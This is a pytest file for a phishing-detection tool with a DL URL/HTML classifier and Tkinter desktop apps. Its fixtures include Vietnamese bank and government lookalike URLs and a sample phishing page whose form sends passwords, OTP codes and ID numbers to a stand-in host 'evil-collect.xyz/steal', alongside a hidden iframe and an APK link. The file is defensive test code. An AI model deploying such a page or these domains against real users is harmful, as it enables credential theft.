"""Tests for Dual-Branch DL Phishing Detector, Light Mode Desktop App, and Test Lab."""

from __future__ import annotations

import py_compile
from pathlib import Path

import pytest

from core.dl_phishing_model import DLPhishingClassifier
from core.scam_detector import ScamDetector
from ui.desktop_app import BG_MAIN, PrivacyGuardDesktopApp
from ui.test_panel_app import FAKE_PHISHING_HTML, PrivacyGuardTestLabApp

PROJECT_ROOT = Path(__file__).resolve().parents[1]


def test_dl_phishing_model_distinguishes_url_and_webpage_and_benign():
    clf = DLPhishingClassifier()
    assert clf.loaded is True

    benign = clf.predict(
        "https://vietcombank.com.vn/vi-vn/ca-nhan",
        html_content="<html><head><title>Vietcombank - Ngân hàng TMCP Ngoại thương</title></head><body>OK</body></html>",
    )
    assert benign["is_phishing"] is False
    assert benign["score_100"] < 40.0

    phish_url = clf.predict("http://dichvucong-vneid.xyz/login/xac-thuc")
    assert phish_url["is_phishing"] is True
    assert phish_url["scam_type"] == "PHISHING_URL"
    assert phish_url["score_100"] >= 50.0
    assert phish_url["latency_ms"] < 50.0

    fake_page = clf.predict(
        "http://portal-verify-2026.top/check",
        html_content=FAKE_PHISHING_HTML,
    )
    assert fake_page["is_phishing"] is True
    assert fake_page["scam_type"] == "FAKE_WEBPAGE"
    assert fake_page["html_prob"] >= 0.5
    assert len(fake_page["html_reasons"]) >= 2


def test_html_features_zeroed_before_nn_when_trained_without_html():
    """Prove that when trained_with_html=False, HTML features [8:15] never enter the NN."""
    import numpy as np

    clf = DLPhishingClassifier()
    assert clf.loaded is True
    assert clf.trained_with_html is False

    captured_tabs = []
    captured_nn_outputs = []
    orig_forward = clf._forward_numpy

    def spy_forward(url_ids, tab_vec):
        captured_tabs.append(tab_vec.copy())
        out = orig_forward(url_ids, tab_vec)
        captured_nn_outputs.append(out)
        return out

    clf._forward_numpy = spy_forward

    rich_html = (
        "<html><head><title>Cổng xác thực tài khoản</title></head><body>"
        "<form action='https://evil-collect.xyz/steal' method='post'>"
        "<input type='password' name='pw'/> Nhập mã OTP và số thẻ CCCD ngay "
        "</form><iframe style='display:none' src='x'></iframe>"
        "<a href='app.apk'>Tải ứng dụng</a></body></html>"
    )
    url = "https://example-portal-check.com/login"

    res_no_html = clf.predict(url, html_content=None)
    res_with_html = clf.predict(url, html_content=rich_html)

    assert len(captured_tabs) == 2
    # HTML feature slots [8:15] (has_html, url_title_match, has_pwd, kw_ratio, ext_form, hidden_iframe, dl_link)
    # must be strictly all zeros going into _forward_numpy in both calls
    assert np.all(captured_tabs[0][8:15] == 0.0)
    assert np.all(captured_tabs[1][8:15] == 0.0)
    assert np.array_equal(captured_tabs[0], captured_tabs[1])
    # Neural network outputs must be bit-for-bit identical regardless of HTML content
    assert captured_nn_outputs[0] == captured_nn_outputs[1]
    assert res_no_html["url_prob"] == res_with_html["url_prob"]
    # Explicit DOM scoring still evaluates HTML outside the NN
    assert res_with_html["html_prob"] > 0.5
    assert len(res_with_html["html_reasons"]) >= 3


def test_scam_detector_analyze_url_returns_friendly_fields():
    det = ScamDetector({})
    res = det.analyze_url("http://mbbank-xacthuc.vip/otp", html_content=FAKE_PHISHING_HTML)
    assert res["is_phishing"] is True
    assert res["score_100"] >= 65.0
    assert res["user_title"]
    assert res["user_summary"]
    assert res["recommended_action"]


def test_desktop_app_light_mode_no_demo_buttons(tmp_path):
    db_path = str(tmp_path / "light_ui.db")
    try:
        app = PrivacyGuardDesktopApp(
            db_path=db_path,
            start_guard=False,
            start_tray=False,
            enable_single_instance=False,
        )
    except Exception as exc:
        pytest.skip(f"Tkinter display unavailable: {exc}")

    try:
        assert app.root.cget("bg") == BG_MAIN
        assert BG_MAIN == "#F8FAFC"
        assert not hasattr(app, "btn_demo")
        assert not hasattr(app, "btn_exfil_demo")
        assert hasattr(app, "url_entry")
        assert hasattr(app, "btn_check_url")
    finally:
        app.exit_completely()


def test_test_panel_app_compiles_and_runs_fake_webpage_test(tmp_path):
    py_compile.compile(str(PROJECT_ROOT / "ui" / "test_panel_app.py"), doraise=True)
    db_path = str(tmp_path / "testlab.db")
    try:
        lab = PrivacyGuardTestLabApp(db_path=db_path)
    except Exception as exc:
        pytest.skip(f"Tkinter display unavailable: {exc}")

    try:
        lab.run_test1_fake_webpage_browser(open_browser=False, hold_sec=0.1)
    finally:
        try:
            lab.root.destroy()
        except Exception:
            pass
